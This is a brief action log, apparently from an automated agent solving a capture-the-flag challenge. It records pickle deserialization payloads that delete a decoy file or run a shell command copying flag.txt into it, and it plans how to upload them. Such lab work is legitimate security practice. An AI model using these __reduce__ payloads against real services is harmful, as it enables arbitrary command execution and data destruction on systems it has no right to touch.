# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 新增事实\n\n### Payload 构造完成\n- `payload_delete_decoy.pkl` (47B): __reduce__ -\u003e (os.remove, ('decoy.txt',))，删除干扰文件使页面回显 flag.txt\n- `payload_echo_flag.pkl` (87B): __reduce__ -\u003e (subprocess.check_output, (['sh','-c','cat flag.txt \u003e decoy.txt'],))，将真实 flag 覆盖写入 decoy.txt 实现回显\n- pickle 协议版本: 4 (\\x80\\x04)，pickletools.dis 确认 REDUCE 指向 subprocess.check_output\n- 本地 pickle.loads 验证: CalledProcessError 证明反序列化确实触发了命令执行\n\n### 上传后可用策略\n- 主路径: 上传 payload_echo_flag.pkl -\u003e 反序列化执行 `cat flag.txt \u003e decoy.txt` -\u003e 后续 GET / 页面显示真实 flag\n- 备选路径: 上传 payload_delete_decoy.pkl -\u003e 删除 decoy.txt -\u003e 后续 GET / 页面进入 else 分支读取 flag.txt","identifier":"evidence_payload_construction","next_movements":[{"id":"echo_pickle_payload_construction","op":"done"}]}
```

